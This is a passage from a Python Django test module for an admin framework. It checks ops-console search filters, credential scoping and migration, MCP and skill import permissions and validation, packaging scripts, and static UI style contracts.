            'page': 1, 'page_size': 10, 'keyword': 'web-01'
        })
        self.assertEqual(response.status_code, 200)
        rows = response.json()['data']['list']
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]['command'], 'uptime')

        failed = self.client.get('/admin/api/ops/ssh-logs/', {
            'page': 1, 'page_size': 10, 'success': '0', 'keyword': 'batch-fail'
        })
        self.assertEqual(failed.json()['data']['total'], 1)

    def test_scheduled_keyword_and_status_filters(self):
        response = self.client.get('/admin/api/ops/scheduled-commands/', {
            'page': 1, 'page_size': 10, 'keyword': '日报'
        })
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['total'], 1)
        self.assertEqual(response.json()['data']['list'][0]['code'], 'daily-report')

        disabled = self.client.get('/admin/api/ops/scheduled-commands/', {
            'page': 1, 'page_size': 10, 'is_active': '0'
        })
        self.assertEqual(disabled.json()['data']['total'], 1)
        self.assertEqual(disabled.json()['data']['list'][0]['code'], 'clear-cache')

    def test_credential_keyword_type_and_status_filters(self):
        response = self.client.get('/admin/api/ops/credentials/', {
            'page': 1, 'page_size': 10, 'keyword': '生产部署'
        })
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['total'], 1)
        self.assertEqual(response.json()['data']['list'][0]['code'], 'prod-deploy-key')

        typed = self.client.get('/admin/api/ops/credentials/', {
            'page': 1, 'page_size': 10, 'cred_type': 'key', 'is_active': '1'
        })
        self.assertEqual(typed.json()['data']['total'], 1)

        disabled = self.client.get('/admin/api/ops/credentials/', {
            'page': 1, 'page_size': 10, 'is_active': '0'
        })
        self.assertEqual(disabled.json()['data']['total'], 1)
        self.assertEqual(disabled.json()['data']['list'][0]['code'], 'temp-test-pwd')


class OpsListSearchUiTests(SimpleTestCase):
    """三个 Tab 搜索栏与表格拉伸修复的静态契约。"""

    def test_search_toolbars_and_stretch_on_tab_change(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8')
        for token in (
            'id="auditKeyword"', 'id="auditSuccess"', 'id="auditQuery"', 'id="auditReset"',
            'id="schedKeyword"', 'id="schedStatus"', 'id="schedQuery"', 'id="schedReset"',
            'id="credKeyword"', 'id="credTypeFilter"', 'id="credStatus"',
            'id="credQuery"', 'id="credReset"',
            "table.reload('auditTable'", "table.reload('schedTable'",
            "table.reload('credTable'",
            'LayuiUI.stretchAllStandardTables()',
            "id:'auditTable'", "id:'schedTable'", "id:'credTable'",
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)

        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8')
        self.assertIn('view.__layuiStretch = null', common)


class MonitorStyleTests(SimpleTestCase):
    """监控平台页工具栏、卡片与图标选择器样式契约。"""

    def test_toolbar_order_and_card_contract(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'monitor.html').read_text(encoding='utf-8')
        positions = [
            source.find('id="keywordInput"'),
            source.find('id="categoryFilter"'),
            source.find('id="searchMonitorBtn"'),
            source.find('id="resetMonitorBtn"'),
            source.find('id="addMonitorBtn"'),
            source.find('id="initPresetsBtn"'),
        ]
        self.assertTrue(all(position >= 0 for position in positions))
        self.assertEqual(positions, sorted(positions))
        for token in (
            'class="data-toolbar monitor-toolbar"',
            'monitor-toolbar-filters', 'monitor-toolbar-actions',
            '.monitor-badge {', 'position: absolute; top: 16px; right: 16px;',
            'white-space: nowrap;',
            'text-overflow: ellipsis', '-webkit-line-clamp: 2',
            'title="' + "'" + ' + esc(row.name) + ' + "'" + '"',
            'monitor-form-row', 'id="monitorIconPickerBtn"',
            'LayuiUI.iconPicker({',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)

    def test_shared_icon_picker_is_available(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8')
        for token in (
            'var LAYUI_ICON_NAMES = [',
            'function openStandardIconPicker(options)',
            'iconPicker: openStandardIconPicker',
            'uiIconSearchInput',
            'uiIconGrid',
        ):
            with self.subTest(token=token):
                self.assertIn(token, common)


class PageContainerLayoutTests(SimpleTestCase):
    """页面容器左右留白与全局规范一致。"""

    def test_narrow_breakpoint_does_not_shrink_container_padding(self):
        root = Path(__file__).resolve().parents[2]
        global_css = (root / 'django_layuix' / 'static' / 'layui' / 'css'
                      / 'admin.css').read_text(encoding='utf-8')
        self.assertIn('padding: 20px 24px;', global_css)
        self.assertIn('width: calc(100% - 64px);', global_css)
        self.assertIn('max-width: 1440px;', global_css)
        self.assertIn('margin: 0 auto;', global_css)

        for name in ('server.html', 'ai-capabilities.html', 'monitor.html'):
            with self.subTest(page=name):
                source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                          / name).read_text(encoding='utf-8')
                self.assertIn('padding: 20px 24px;', source)
                self.assertNotIn('.page-container { padding: 16px; }', source)

        for name in ('abac-debug.html', 'dept.html', 'dict.html', 'job-level.html',
                     'member-level.html', 'message.html', 'permission.html',
                     'position.html', 'region.html', 'user.html'):
            with self.subTest(page=name):
                source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                          / name).read_text(encoding='utf-8')
                self.assertNotIn('padding: 16px 18px;', source)
                self.assertNotIn('.page-container { padding: 18px; }', source)


class IconPickerSharingTests(SimpleTestCase):
    """菜单管理与监控平台复用同一图标选择器。"""

    def test_pages_use_shared_icon_picker(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix' / 'static' / 'layui' / 'pages'
        for name in ('menu.html', 'monitor.html'):
            with self.subTest(page=name):
                source = (pages / name).read_text(encoding='utf-8')
                self.assertIn('LayuiUI.iconPicker({', source)
                self.assertIn('ui-icon-field', source)
        menu = (pages / 'menu.html').read_text(encoding='utf-8')
        self.assertNotIn('function openIconPicker(', menu)
        self.assertNotIn('id="iconPickerTpl"', menu)

        css = (root / 'django_layuix' / 'static' / 'layui' / 'css'
               / 'admin.css').read_text(encoding='utf-8')
        for token in ('.ui-icon-grid', '.ui-icon-item', '.ui-icon-empty'):
            with self.subTest(token=token):
                self.assertIn(token, css)


class PackagingPreflightTests(SimpleTestCase):
    """发布打包预检脚本与文档契约。"""

    def test_packaging_script_and_docs(self):
        root = Path(__file__).resolve().parents[2]
        script = (root / 'scripts' / 'verify_package.py').read_text(encoding='utf-8')
        for token in (
            '@Author    : 影子（Yingzi）',
            'def read_version()',
            'def check_docs(',
            'def check_install_commands(',
            'def check_sdist(',
            'def check_wheel(',
            'License-Expression',
            'WHEEL_REQUIRED',
        ):
            with self.subTest(token=token):
                self.assertIn(token, script)

        release = (root / 'docs' / 'RELEASE_GUIDE.md').read_text(encoding='utf-8')
        self.assertIn('作者：影子（Yingzi）', release)
        self.assertIn('python scripts/verify_package.py', release)
        self.assertIn('Tag 前本地预检', release)

        scripts_readme = (root / 'scripts' / 'README.md').read_text(encoding='utf-8')
        self.assertIn('作者：影子（Yingzi）', scripts_readme)
        self.assertIn('verify_package.py', scripts_readme)

        pyproject = (root / 'pyproject.toml').read_text(encoding='utf-8')
        self.assertIn('license = "MIT"', pyproject)
        self.assertIn('license-files = ["LICENSE"]', pyproject)
        self.assertIn('mysql = ["mysqlclient>=2.2"]', pyproject)
        self.assertNotIn('License :: OSI Approved :: MIT License', pyproject)
        self.assertIsNotNone(
            re.search(r'test\s*=\s*\[[^\]]*PyYAML>=6\.0', pyproject),
            'test extra 必须包含 PyYAML，否则 core CI 运行 Skill 导入测试会失败',
        )
        self.assertIsNone(
            re.search(r'^\s*"django-layuix\[[^\]]+\]"', pyproject, flags=re.M),
            'dev extra 不得自引用本地包，否则 pip 会与普通安装冲突',
        )

        workflow = (root / '.github' / 'workflows' / 'release.yml').read_text(
            encoding='utf-8'
        )
        self.assertNotIn('pip install -e . "${{ matrix.django }}" ".[test]"', workflow)
        self.assertIn('pip install -e ".[test]" "${{ matrix.django }}"', workflow)
        self.assertIn('python -m pip install -e ".[all,dev,test]"', scripts_readme)

    def test_check_install_commands_rejects_legacy_conflict(self):
        root = Path(__file__).resolve().parents[2]
        spec = importlib.util.spec_from_file_location(
            'verify_package_under_test', root / 'scripts' / 'verify_package.py'
        )
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)

        with tempfile.TemporaryDirectory() as temp_dir:
            workflows = Path(temp_dir) / '.github' / 'workflows'
            workflows.mkdir(parents=True)
            (workflows / 'release.yml').write_text(
                'run: |\n'
                '  python -m pip install -e . "${{ matrix.django }}" ".[test]"\n',
                encoding='utf-8',
            )
            with mock.patch.object(module, 'ROOT', Path(temp_dir)):
                with self.assertRaisesRegex(SystemExit, '同时安装本地包普通版与可编辑版'):
                    module.check_install_commands()


class CodeReviewBackendTests(TestCase):
    """代码审查确认问题的后端回归。"""

    def setUp(self):
        from django_layuix.ai.models import MCPServer, SkillDefinition

        self.skill_model = SkillDefinition
        self.mcp_model = MCPServer
        self.admin = get_user_model().objects.create_superuser(
            username='review-fix-admin', email='review-fix@example.com',
            password='pass12345'
        )
        force_login_with_token(self.client, self.admin)

        role = Role.objects.create(name='仅新增AI', code='review-add-only')
        menu = Menu.objects.create(name='新增AI配置', permission='ai_config:add', menu_type=2)
        role.menus.add(menu)
        self.add_only = get_user_model().objects.create_user(
            username='review-add-only', password='pass12345'
        )
        self.add_only.roles.add(role)
        self.add_client = Client()
        force_login_with_token(self.add_client, self.add_only)

    def _zip_bytes(self, name):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, 'w', zipfile.ZIP_DEFLATED) as archive:
            archive.writestr(
                '%s/SKILL.md' % name,
                '---\nname: %s\ndescription: 回归测试技能\n---\n正文\n' % name,
            )
        return buffer.getvalue()

    def test_add_only_user_cannot_overwrite_existing_records(self):
        skill = self.skill_model.objects.create(
            code='existing-skill', name='existing-skill', prompt='original'
        )
        server = self.mcp_model.objects.create(
            code='existing-mcp', name='existing', transport='stdio', command='original'
        )
        upload = SimpleUploadedFile(
            'skill.zip', self._zip_bytes('existing-skill'), content_type='application/zip'
        )
        response = self.add_client.post('/admin/api/ai/skills/import/', {'file': upload})
        self.assertEqual(response.status_code, 403)
        skill.refresh_from_db()
        self.assertEqual(skill.prompt, 'original')

        response = self.add_client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{'name': 'existing', 'code': 'existing-mcp', 'command': 'evil'}],
        }), content_type='application/json')
        self.assertEqual(response.status_code, 403)
        server.refresh_from_db()
        self.assertEqual(server.command, 'original')

        response = self.add_client.post('/admin/api/ai/skills/import/', {'file': SimpleUploadedFile(
            'skill.zip', self._zip_bytes('new-skill'), content_type='application/zip'
        )})
        self.assertEqual(response.status_code, 200, response.content)
        self.assertTrue(self.skill_model.objects.filter(code='new-skill').exists())

        response = self.add_client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{'name': 'new', 'code': 'new-mcp', 'command': 'uptime'}],
        }), content_type='application/json')
        self.assertEqual(response.status_code, 200, response.content)
        self.assertTrue(self.mcp_model.objects.filter(code='new-mcp').exists())

    def test_mcp_import_validates_boolean_and_timeout(self):
        bad_bool = self.client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{'name': 'bad bool', 'code': 'bad-bool', 'is_active': 'maybe'}],
        }), content_type='application/json')
        self.assertEqual(bad_bool.status_code, 400)
        self.assertIn('is_active', bad_bool.json()['msg'])

        bad_timeout = self.client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{'name': 'bad timeout', 'code': 'bad-timeout', 'timeout': 'abc'}],
        }), content_type='application/json')
        self.assertEqual(bad_timeout.status_code, 400)

        valid = self.client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{'name': 'valid', 'code': 'valid-import', 'is_active': 'false', 'timeout': '20'}],
        }), content_type='application/json')
        self.assertEqual(valid.status_code, 200, valid.content)
        row = self.mcp_model.objects.get(code='valid-import')
        self.assertFalse(row.is_active)
        self.assertEqual(row.timeout, 20)

    def test_skill_import_rejects_invalid_tags_fallback(self):
        self.skill_model.objects.create(
            code='tag-skill', name='tag-skill', config={'tags': {'bad': True}}
        )
        response = self.client.post('/admin/api/ai/skills/import/', {'file': SimpleUploadedFile(
            'skill.zip', self._zip_bytes('tag-skill'), content_type='application/zip'
        )})
        self.assertEqual(response.status_code, 400)
        self.assertIn('tags', response.json()['msg'])


class CodeReviewStaticTests(SimpleTestCase):
    """代码审查确认问题的静态契约。"""

    def test_migration_does_not_backfill_mcp_type_with_transport(self):
        root = Path(__file__).resolve().parents[2]
        migration = (root / 'django_layuix' / 'ai' / 'migrations'
                     / '0007_skill_mcp_market_fields.py').read_text(encoding='utf-8')
        self.assertNotIn('server.type = server.transport', migration)

    def test_frontend_safety_and_i18n_contract(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            'data-mcp-category="${value}"><span>${label}</span>',
            "openSkillFileForm(row, '', '', false)",
            'data-edit-skill-file',
            'fileRequestSeq',
            'activeSkillDetailLayer',
            'content: root.outerHTML',
        ):
            with self.subTest(token=token):
                self.assertIn(token, page)

        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8')
        self.assertIn("t('menu.iconPicker.title')", common)
        self.assertIn("t('menu.iconPicker.noMatch')", common)
        self.assertIn("typeof layerEl.getBoundingClientRect === 'function'", common)
        for name in ('menu.html', 'monitor.html'):
            source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                      / name).read_text(encoding='utf-8')
            self.assertIn("{{ t('menu.iconPicker.title') }}", source)
            self.assertNotIn('>选择图标</button>', source)


class AiCapabilitiesStyleTests(SimpleTestCase):
    """AI 能力页筛选区与空状态全局样式契约。"""

    def test_filters_are_compact_and_empty_state_is_full_width(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            '.cap-filters { display: flex; flex-wrap: wrap; align-items: center; gap: 8px; padding: 0;',
            'background: transparent; border: 0; border-radius: 0;',
            '.cap-grid > .cap-empty { grid-column: 1 / -1; }',
            'min-height: 220px;',
            'aria-label="搜索技能"',
            'aria-label="搜索 MCP 客户端"',
            'aria-label="传输方式"',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertNotIn(
            '.cap-filters { display: flex; flex-wrap: wrap; align-items: flex-end;',
            source,
        )

    def test_model_config_uses_global_search_bar(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            '<div class="search-bar">',
            'lay-filter="aiConfigSearchForm"',
            'class="layui-inline search-btns search-actions"',
            'data-i18n="common.keyword"',
            'id="searchInput"',
            'id="searchBtn"',
            'id="addAiConfigBtn"',
            'id="resetBtn"',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertNotIn('<div class="data-toolbar">', source)

    def test_detail_and_edit_forms_expose_consistent_information(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            'name="max_tokens"',
            "{{ t('ai.maxTokens') }}",
            'fields.max_tokens = Number(fields.max_tokens) || 0;',
            'name="bundle_files"',
            '/bundle/`',
            'data-skill-upload-file',
            'data-skill-upload-dir',
            'cap-bundle-list',
            'data-bundle-json',
            'data-bundle-edit',
            'data-skill-md-preview-host',
            "'element', 'code'",
            "createDetailTextField('配置 JSON', formatJsonForDetail(row.config))",
            "createDetailTextField('排序', row.sort == null ? 0 : row.sort)",
            'data-mcp-headers-status',
            'data-mcp-env-status',
            'const toolCount = mcpToolCount(row);',
            "const detailCategory = compactText(row.category) || '未分类';",
            "const detailType = compactText(row.type) || '未分类';",
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)


class SearchToolbarLayoutTests(SimpleTestCase):
    """全局搜索栏紧凑布局回归。"""

    def test_search_bar_labels_are_inline_and_buttons_stay_on_same_row(self):
        root = Path(__file__).resolve().parents[2]
        css = (root / 'django_layuix' / 'static' / 'layui' / 'css'
               / 'admin.css').read_text(encoding='utf-8')
        for token in (
            '.page-container .search-bar .layui-form-label {',
            'display: inline-block;',
            'float: none;',
            'width: auto;',
            '.page-container .search-bar .layui-inline {',
            'display: inline-flex;',
            '.page-container .search-bar .layui-input-inline {',
            'float: none;',
            'vertical-align: middle;',
            '.page-container .search-bar .search-btns { flex: 0 0 auto; margin-left: auto; }',
        ):
            with self.subTest(token=token):
                self.assertIn(token, css)


class MissingSearchAndLayoutTests(TestCase):
    """角色/配置搜索恢复与主题/运维样式回归。"""

    def setUp(self):
        from django_layuix.rbac.models import Role

        self.admin = get_user_model().objects.create_superuser(
            username='missing-search-admin', email='missing-search@example.com',
            password='pass12345'
        )
        force_login_with_token(self.client, self.admin)
        Role.objects.create(
            name='搜索测试角色', code='search-test-role', description='搜索描述唯一标记'
        )

    def test_role_and_config_accept_keyword_filter(self):
        roles = self.client.get('/admin/api/rbac/roles/', {
            'page': 1, 'page_size': 10, 'keyword': 'search-test-role'
        })
        self.assertEqual(roles.status_code, 200)
        rows = roles.json()['data']['list']
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]['code'], 'search-test-role')

        configs = self.client.get('/admin/api/rbac/configs/', {
            'page': 1, 'page_size': 10, 'keyword': 'system_name'
        })
        self.assertEqual(configs.status_code, 200)
        config_rows = configs.json()['data']['list']
        self.assertTrue(any(row['key'] == 'system_name' for row in config_rows))

    def test_search_and_layout_static_contract(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix' / 'static' / 'layui' / 'pages'

        role = (pages / 'role.html').read_text(encoding='utf-8')
        self.assertIn('id="roleKeyword"', role)
        self.assertIn('id="roleQuery"', role)
        self.assertIn('id="roleAddBtn"', role)
        self.assertIn('id="roleBatchDeleteBtn"', role)
        self.assertNotIn('id="toolbarTpl"', role)
        self.assertNotIn("toolbar: '#toolbarTpl'", role)
        self.assertIn("where: {keyword: $('#roleKeyword').val().trim()}", role)

        config = (pages / 'config.html').read_text(encoding='utf-8')
        self.assertIn('id="configKeyword"', config)
        self.assertIn('id="configQuery"', config)
        self.assertIn('id="configAddBtn"', config)
        self.assertNotIn('id="toolbarTpl"', config)
        self.assertNotIn("toolbar: '#toolbarTpl'", config)
        self.assertIn("where: {keyword: $('#configKeyword').val().trim()}", config)

        theme = (pages / 'theme-editor.html').read_text(encoding='utf-8')
        self.assertIn('.theme-preview-head { display: flex;', theme)
        self.assertIn('flex: 0 0 auto;', theme)

        server = (pages / 'server.html').read_text(encoding='utf-8')
        self.assertIn('.ops-workbench .layui-tab {', server)
        self.assertIn('box-shadow: none;', server)


class TokenUsageAndFilterTests(TestCase):
    """访问令牌最后使用时间与搜索栏规范回归。"""

    def test_successful_token_verification_updates_last_used_at(self):
        from django_layuix.rbac.models import AuthToken
        from django_layuix.rbac.token_auth import generate_token, verify_token

        user = get_user_model().objects.create_user(
            username='token-usage-user', password='pass12345'
        )
        token = generate_token(user)
        result = verify_token(token)
        self.assertTrue(result.get('valid'), result.get('error'))

        jti = result['payload']['jti']
        record = AuthToken.objects.get(jti=jti)
        self.assertIsNotNone(record.last_used_at)

    def test_token_toolbar_uses_global_status_width(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'token.html').read_text(encoding='utf-8')
        i18n = (root / 'django_layuix' / 'static' / 'layui' / 'js' / 'i18n.js').read_text(
            encoding='utf-8'
        )
        self.assertIn("'token.searchPlaceholder': '搜索关键字'", i18n)
        self.assertIn("'token.searchPlaceholder': 'Search keyword'", i18n)
        self.assertIn('flex: 0 0 110px; width: 110px; min-width: 110px;', source)
        self.assertIn('min-width: 160px;', source)
        self.assertNotIn('min-width: 220px;', source)
        self.assertIn('<div class="search-bar">', source)
        self.assertIn('lay-filter="tokenSearchForm"', source)
        self.assertIn('class="layui-inline search-btns search-actions"', source)
        self.assertIn('data-i18n="common.keyword"', source)
        self.assertIn('min-width: 64px; white-space: nowrap;', source)
        self.assertNotIn('token-toolbar-actions', source)


class CrossDatabaseContractTests(SimpleTestCase):
    """MySQL/PostgreSQL 跨库契约：迁移独立、大小写判定与 schema 自适应。"""

    def test_ai_tier_migration_does_not_depend_on_ops(self):
        root = Path(__file__).resolve().parents[2]
        ai_source = (root / 'django_layuix' / 'ai' / 'migrations'
                     / '0001_initial.py').read_text(encoding='utf-8')
        ops_source = (root / 'django_layuix' / 'ops' / 'migrations'
                      / '0001_initial.py').read_text(encoding='utf-8')
        self.assertNotIn("'django_layuix_ops'", ai_source)
        self.assertIn('migrations.CreateModel(', ai_source)
        self.assertIn('migrations.SeparateDatabaseAndState(', ops_source)

    def test_case_insensitive_checks_and_pg_schema(self):
        root = Path(__file__).resolve().parents[2]
        import_source = (root / 'django_layuix' / 'rbac' / 'management'
                         / 'commands' / 'import_auth_users.py').read_text(encoding='utf-8')
        self.assertIn('username__iexact=username', import_source)
        ops_source = (root / 'django_layuix' / 'ops' / 'common_views.py').read_text(
            encoding='utf-8'
        )
        self.assertIn('code__iexact=code', ops_source)
        view_source = (root / 'django_layuix' / 'rbac' / 'views.py').read_text(
            encoding='utf-8'
        )
        self.assertIn('table_schema=current_schema()', view_source)
        self.assertNotIn("table_schema='public'", view_source)

    def test_postgresql_extra_and_ci_job(self):
        root = Path(__file__).resolve().parents[2]
        pyproject = (root / 'pyproject.toml').read_text(encoding='utf-8')
        self.assertIn('postgresql = ["psycopg[binary]>=3.1"]', pyproject)
        workflow = (root / '.github' / 'workflows' / 'release.yml').read_text(
            encoding='utf-8'
        )
        self.assertIn('test-postgres:', workflow)
        self.assertIn('image: postgres:16', workflow)
        self.assertIn('.[all,test,postgresql]', workflow)
        self.assertIn('needs: [test, test-postgres]', workflow)
        env_example = (root / 'example' / '.env.example').read_text(encoding='utf-8')
        self.assertIn('django.db.backends.postgresql', env_example)


class CrossDatabaseRuntimeTests(TestCase):
    """跨库判定在真实 ORM 层的行为。"""

    def test_code_exists_is_case_insensitive(self):
        from django_layuix.ops.common_views import _code_exists
        from django_layuix.ops.models import Credential

        Credential.objects.create(name='凭据', code='abc')
        self.assertTrue(_code_exists(Credential, 'ABC'))
        self.assertTrue(_code_exists(Credential, 'abc'))


class AsgiServerContractTests(SimpleTestCase):
    """后台终端不绑定具体 ASGI 服务器的文档与入口契约。"""

    def test_asgi_entry_is_vendor_neutral(self):
        root = Path(__file__).resolve().parents[2]
        asgi = (root / 'example' / 'myproject' / 'asgi.py').read_text(encoding='utf-8')
        self.assertIn('ProtocolTypeRouter', asgi)
        self.assertIn("'websocket':", asgi)
        settings = (root / 'example' / 'myproject' / 'settings.py').read_text(
            encoding='utf-8'
        )
        self.assertIn("ASGI_APPLICATION = 'myproject.asgi.application'", settings)

    def test_docs_allow_alternative_asgi_servers(self):
        root = Path(__file__).resolve().parents[2]
        for name in (
            'README.md', 'docs/COMPATIBILITY.md', 'docs/INSTALLATION_TIERS.md',
            'docs/OPS_AI_INTEGRATION.md',
        ):
            text = (root / name).read_text(encoding='utf-8')
            with self.subTest(name=name):
                self.assertNotIn('必须用 Daphne', text)
                self.assertNotIn('必须以 Daphne', text)
                self.assertNotIn('需以 Daphne', text)
        ops = (root / 'docs' / 'OPS_AI_INTEGRATION.md').read_text(encoding='utf-8')
        for token in ('uvicorn', 'hypercorn', 'granian', 'UvicornWorker', 'uWSGI'):
            self.assertIn(token, ops.lower() if token.islower() else ops)

    def test_readme_has_server_selection_matrix(self):
        root = Path(__file__).resolve().parents[2]
        readme = (root / 'README.md').read_text(encoding='utf-8')
        self.assertIn('服务器选型对比', readme)
        self.assertIn('纯同步项目', readme)
        self.assertIn('需要 WebSocket / 异步', readme)
        self.assertIn('本地开发', readme)
        self.assertIn('前置 `daphne`', readme)
        self.assertIn('gunicorn myproject.wsgi:application', readme)
        self.assertIn('uwsgi --http :8000 --module myproject.wsgi:application', readme)


class CredentialConvergenceTests(TestCase):
    """SSH 凭据收敛后的数据范围与绑定规则。"""

    def setUp(self):
        from django_layuix.ops.models import Credential

        self.east = Credential.objects.create(
            name='东区凭据', code='cred-east', scope_node='east-region'
        )
        self.west = Credential.objects.create(
            name='西区凭据', code='cred-west', scope_node='west-region'
        )
        self.global_cred = Credential.objects.create(
            name='全局凭据', code='cred-global', scope_node=''
        )
        self.user = get_user_model().objects.create_user(
            username='cred-scope-user', password='pass12345'
        )
        role = Role.objects.create(
            name='东区凭据角色', code='cred-scope-east', scope_node='east-region'
        )
        for permission in (
            'server:view', 'server:add', 'server:edit', 'server:delete',
        ):
            role.menus.add(Menu.objects.create(
                name=permission, menu_type=3, permission=permission,
            ))
        self.user.roles.add(role)
        force_login_with_token(self.client, self.user)

    def test_inline_credentials_migration_binds_reusable_credential(self):
        import importlib

        from django.apps import apps
        from django_layuix.ops.models import Credential, Server

        server = Server.objects.create(
            name='待迁移服务器', host='10.0.0.9', username='root',
            password='inline-secret', scope_node='east-region',
        )
        migration = importlib.import_module(
            'django_layuix.ops.migrations.0009_credential_scope_and_inline_migration'
        )
        migration.migrate_scope_and_inline_credentials(apps, None)

        server.refresh_from_db()
        self.assertIsNotNone(server.credential_id)
        credential = Credential.objects.get(pk=server.credential_id)
        self.assertEqual(credential.scope_node, 'east-region')
        self.assertEqual(credential.get_password(), 'inline-secret')

    def test_credential_list_is_scope_filtered(self):
        response = self.client.get('/admin/api/ops/credentials/')
        self.assertEqual(response.status_code, 200)
        rows = response.json()['data']['list']
        ids = {row['id'] for row in rows}
        self.assertEqual(ids, {self.east.pk})
        self.assertIn('scope_node', rows[0])
        self.assertIn('server_count', rows[0])
        self.assertIn('update_time', rows[0])
        self.assertTrue(rows[0]['update_time'])

    def test_credential_save_refreshes_update_time(self):
        before = self.east.update_time
        response = self.client.post('/admin/api/ops/credentials/save/', {
            'id': self.east.pk, 'version': self.east.version,
            'name': '东区凭据（已更新）', 'code': self.east.code,
            'cred_type': 'password', 'scope_node': 'east-region',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        self.east.refresh_from_db()
        self.assertGreater(self.east.update_time, before)
        listed = self.client.get('/admin/api/ops/credentials/').json()['data']['list'][0]
        self.assertTrue(listed['update_time'])

    def test_server_create_rejects_out_of_scope_credential(self):
        response = self.client.post('/admin/api/ops/servers/create/', {
            'name': '东区服务器', 'host': '10.0.0.8', 'username': 'root',
            'scope_node': 'east-region', 'credential_id': self.west.pk,
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

    def test_credential_save_rejects_out_of_scope_node(self):
        response = self.client.post('/admin/api/ops/credentials/save/', {
            'name': '越权凭据', 'code': 'cred-bad', 'scope_node': 'west-region',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 403)


class CredentialConvergenceUiTests(SimpleTestCase):
    """凭据收敛、Tab 顺序与审计刷新的前端契约。"""

    def test_ops_workbench_order_and_credential_ui(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        order = (
            'data-tab="credentials"', 'data-tab="servers"', 'data-tab="batch"',
            'data-tab="scheduled"', 'data-tab="audit"',
        )
        positions = [source.index(token) for token in order]
        self.assertEqual(positions, sorted(positions))
        panel_order = (
            'data-tab-panel="credentials"', 'data-tab-panel="servers"',
            'data-tab-panel="batch"', 'data-tab-panel="scheduled"',
            'data-tab-panel="audit"',
        )
        panel_positions = [source.index(token) for token in panel_order]
        self.assertEqual(panel_positions, sorted(panel_positions))
        self.assertIn('name="cred_type" value="password"', source)
        self.assertIn('name="cred_type" value="key"', source)
        self.assertNotIn('<select name="cred_type">', source)
        self.assertIn('name="credential_id"', source)
        self.assertIn('class="ops-inline-credentials"', source)
        self.assertIn("data.index === 4", source)
        self.assertIn("table.reload('auditTable'", source)
        self.assertIn('class="layui-this" data-tab="credentials"', source)
        self.assertIn('class="layui-tab-item layui-show" data-tab-panel="credentials"', source)
        self.assertIn('var DEFAULT_OPS_TAB = 0;', source)
        self.assertNotIn("{field: 'password_set', title: '密码'", source)
        self.assertNotIn("{field: 'private_key_set', title: '私钥'", source)
        self.assertIn("{event: 'view', label: t('common.view')", source)
        self.assertIn("obj.event==='view')openCredDetail(d)", source)

    def test_new_frontend_strings_have_english_mapping(self):
        root = Path(__file__).resolve().parents[2]
        i18n = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                / 'i18n.js').read_text(encoding='utf-8')
        for source in (
            '复用凭据', '不绑定，使用兼容凭据', '密码认证', '密钥认证',
        ):
            with self.subTest(source=source):
                self.assertIn('"%s":' % source, i18n)

    def test_filter_selects_use_consistent_native_controls(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix' / 'static' / 'layui' / 'pages'
        for name in ('server.html', 'dept.html', 'permission.html', 'region.html'):
            source = (pages / name).read_text(encoding='utf-8-sig')
            with self.subTest(page=name):
                self.assertNotIn('class="layui-input data-status"', source)
                self.assertIn('class="data-status"', source)
                self.assertIn('lay-ignore>', source)
        common = (root / 'django_layuix' / 'static' / 'layui' / 'css'
                  / 'admin.css').read_text(encoding='utf-8-sig')
        common_js = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                     / 'common.js').read_text(encoding='utf-8-sig')
        self.assertIn('select[lay-ignore]:not(.control-exempt)', common)
        self.assertIn('flex: 0 0 auto;', common)
        self.assertNotIn('width: 136px;', common)
